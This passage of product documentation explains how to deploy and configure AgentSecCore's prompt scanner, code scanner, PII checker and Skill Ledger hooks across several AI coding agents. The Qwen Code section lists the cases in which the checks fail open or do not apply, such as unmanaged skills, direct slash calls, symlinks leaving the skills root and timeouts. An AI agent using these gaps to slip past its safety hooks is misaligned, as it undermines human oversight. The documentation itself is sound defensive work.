bash "$ASC_ADAPTER_DIR/hermes/scripts/deploy.sh"

# Qwen Code
bash "$ASC_ADAPTER_DIR/qwencode/scripts/deploy.sh"

# Codex
bash "$ASC_ADAPTER_DIR/codex/install.sh"

# Qoder
bash "$ASC_ADAPTER_DIR/qoder/install.sh"
```

The default Cosh-NG extension is staged under
`/usr/local/share/anolisa/extensions/agent-sec-core`. File installation does not
write Cosh's user configuration. At the Cosh prompt, inspect and enable it:

```text
/extensions list
/extensions enable agent-sec-core
/extensions reload
```

For custom extension locations or an existing same-named user copy, follow
[Cosh extension discovery and source selection](../cosh-ng/core/extensions.md).

### OpenClaw

Enable the adapter with ANOLISA:

```bash
anolisa adapter enable sec-core openclaw
```

After deployment, configure:

```bash
# Enable prompt scan blocking
openclaw config set plugins.entries.agent-sec.config.promptScanBlock true

# Enable code scan approval mode
openclaw config set plugins.entries.agent-sec.config.codeScanRequireApproval true

# Restart gateway to load
openclaw gateway restart
```

### Hermes

Enable the adapter with ANOLISA:

```bash
anolisa adapter enable sec-core hermes
```

Plugin config at `~/.hermes/plugins/agent-sec-core-hermes-plugin/config.toml`:

```toml
[capabilities.code-scan]
enabled = true
timeout = 10
enable_block = false    # false=observe, true=block

[capabilities.pii-scan-user-input]
enabled = true
timeout = 10
policy = "observe"      # observe (default) | block
include_low_confidence = false

[capabilities.prompt-scan-user-input]
enabled = true
timeout = 15

[capabilities.observability]
enabled = true
timeout = 5

[capabilities.skill-ledger]
enabled = true
timeout = 5
policy = "observe"      # observe (default) | block
```

Running `deploy.sh` or `anolisa adapter enable sec-core hermes` again keeps
your `config.toml`, appends sections for capabilities it does not define, and
writes the shipped defaults to `config.toml.dist`. Changed defaults in existing
sections are not applied. `adapter enable` leaves a symlinked `config.toml`
untouched, so add new sections to it yourself.

`timeout` is a required key for every Hermes capability. `prompt-scan-user-input`
is audit-only and does not register `transform_llm_output`; it has no `enable_block`
or `policy` field. Hermes maps legacy `warn` / `ask` policies for PII Checker and
Skill Ledger to `observe` with a host diagnostic. Hermes does not register a PII
model-output transform; it audits model output at `post_llm_call`, while `block` applies only at
the native `pre_tool_call` boundary.
The `timeout = 15` value is Hermes capability configuration, not
`PROMPT_SCANNER_TIMEOUT`; Hermes does not read the prompt scanner timeout environment
variable.

### Qwen Code

Enable the user-scoped extension with ANOLISA:

```bash
anolisa adapter enable sec-core qwencode
```

The synchronous `PreToolUse` hook protects only model-triggered Qwen Code
`skill` Tool calls for managed project (`.qwen/skills`) and user
(`$QWEN_HOME/skills`, defaulting to `~/.qwen/skills`) skills.

On V2, check the [daemon's directory scope](skillsec-v2.md#system-configuration-and-trust)
before scanning. Fresh core installs disable default directory discovery. For
paths outside the current scope, add the absolute Skill directories to
`managedSkillDirs` and restart the daemon. Then scan or certify each Skill
and check its status. Scanning cannot authorize a directory outside the scope.

```bash
agent-sec-cli skill-ledger scan .qwen/skills/<skill>
agent-sec-cli skill-ledger scan "${QWEN_HOME:-$HOME/.qwen}/skills/<skill>"
agent-sec-cli skill-ledger show .qwen/skills/<skill>
agent-sec-cli skill-ledger show "${QWEN_HOME:-$HOME/.qwen}/skills/<skill>"
```

`show` returns `managed=false` only for an unmanaged Skill; a normal exposure
summary without that marker is managed. Unmanaged skills always fail open,
including when blocking is enabled. The default policy is `ask`; set the policy
in the trusted environment that starts Qwen Code:

```bash
SKILL_LEDGER_MODE=observe qwen  # observe only
SKILL_LEDGER_MODE=warn qwen   # emit a non-blocking diagnostic; continue
SKILL_LEDGER_MODE=ask qwen    # ask before use (default)
SKILL_LEDGER_MODE=block qwen  # deny a non-empty exposure warning
```

Qwen Code 0.19.9 records non-blocking `systemMessage` values in the session debug log
but does not render them in its TTY; native `permissionDecision=ask/deny` and
enforceable `block` decisions are unaffected.

The hook follows the existing Skill Ledger exposure message, including prior
`decide` actions. Normal `pass` and `warn` states are allowed; managed `none`,
`drifted`, `deny`, and `tampered` states can warn, ask, or block when their
exposure message is non-empty. `ask` falls back to denial in Qwen Code contexts
that cannot prompt, such as headless runs and background subagents.

Only disk skills that Qwen Code exposes to the model enter Ledger validation.
A disk skill hidden by `disable-model-invocation` or `skills.disabled` fails
open so its Ledger state cannot block a same-named file command or MCP prompt.
Unreadable or invalid Qwen settings also fail open because the public hook input
does not identify the final dispatch source.

The protection boundary intentionally excludes direct `/skill-name` and stacked
slash-skill expansion, extension skills, `.agents/skills`, bundled skills, and
symlinks whose targets leave the corresponding `.qwen/skills` root. Missing CLI
or keys, initialization failure, inaccessible or ambiguous paths or settings,
timeouts, and invalid output are diagnosed and fail open. There is no startup
preflight, background scan, cache, or automatic configuration repair.

### Codex

Enable the adapter with ANOLISA:

```bash
anolisa adapter enable sec-core codex
```

The adapter registers `agent-sec-core` as a Codex plugin through the bundled
`agent-sec` marketplace, so `codex` and `agent-sec-cli` must both be on `PATH`
before enabling it. The registered hooks are:

| Codex hook | Checks |
|------------|--------|
| `UserPromptSubmit` | prompt scanner, PII checker, Skill Ledger, observability |
| `PreToolUse` | code scanner (`Bash` matcher), PII checker, observability |
| `PostToolUse` | PII checker, observability |
| `Stop` | observability |

Codex supports `observe` and `block` for `CODE_SCANNER_MODE`; `ask` is treated as
unset. Its prompt scanner is separate and accepts only `observe` or `deny`; use
`PROMPT_SCANNER_MODE=deny` for prompt blocking.

Hooks read policy settings from their own process environment. If the Codex TUI
connects to an already running `codex app-server`, the TUI does not forward
these variables to it. Set them in the server's startup environment and restart
the server after changing them.

For a daemon managed by Codex 0.173.0, use the same `CODEX_HOME` that
was used to start it. The following example checks the running version
and restarts the daemon with PII blocking enabled.

```bash
codex app-server daemon version
PII_CHECKER_MODE=block codex app-server daemon restart
```

If `restart` reports `app server is running but is not managed by codex app-server daemon`,
set the variables in the service or launcher that originally started the
app-server, then use it to stop and relaunch that process.

The example below applies when hooks inherit the environment used to launch `codex`.

```bash
CODE_SCANNER_MODE=block PROMPT_SCANNER_MODE=deny PII_CHECKER_MODE=block codex
```

### Qoder

Enable the adapter with ANOLISA:

```bash
anolisa adapter enable sec-core qoder
```

The adapter installs a Qoder CLI plugin via `qodercli plugins install`. Restart
Qoder CLI or run `/plugins reload` afterwards. The registered hooks are:

| Qoder hook | Checks |
|------------|--------|
| `UserPromptSubmit` | observability, PII checker, prompt scanner |
| `PreToolUse` | observability, Skill Ledger (`Skill` matcher), code scanner (`Bash` matcher), PII checker |
| `PostToolUse` | observability, PII checker |
| `PostToolUseFailure` | observability |
| `Stop` / `StopFailure` | observability |

The Skill Ledger hook resolves user Skills from `~/.qoder/skills/` before project
Skills from `<cwd>/.qoder/skills/`, runs a read-only `skill-ledger check`, and
applies `SKILL_LEDGER_MODE` (default `ask`). Each check carries Qoder trace
identifiers into the security audit log.

Qoder supports `observe`, `ask`, and `block` for `CODE_SCANNER_MODE`. Its prompt
scanner is separate and accepts only `observe` or `deny`; use
`PROMPT_SCANNER_MODE=deny` for prompt blocking:

```bash
CODE_SCANNER_MODE=ask PROMPT_SCANNER_MODE=deny SKILL_LEDGER_MODE=block qoder
```

### Cosh-NG

Cosh-NG uses the adapter ID `cosh` and discovers both user and system extension
directories.

For a package install, enable the adapter in the target user's configuration:

```bash
anolisa adapter enable sec-core cosh
```

Hooks are loaded when Cosh-NG starts.

Extension path:
- User install: `~/.copilot-shell/extensions/agent-sec-core/`
- Default source install: `/usr/local/share/anolisa/extensions/agent-sec-core/`
- RPM install: `/usr/share/anolisa/extensions/agent-sec-core/`

## FAQ

**Q: Does AgentSecCore consume Tokens?**

A: No. All processing is local. No external API calls, no Token cost.

**Q: How do I update the ML model for prompt scanning?**

A: Run `ollama pull modelscope.cn/ANOLISA/Qwen3Guard-Gen-0.6B-GGUF` to fetch the
current model, then run `agent-sec-cli scan-prompt warmup` to verify that Ollama
can serve it. `warmup` never downloads models automatically.

**Q: What does Skill Ledger `tampered` mean?**

A: Files are unchanged but the digital signature verification failed — the manifest metadata itself may have been modified. Stop using the skill immediately and investigate.
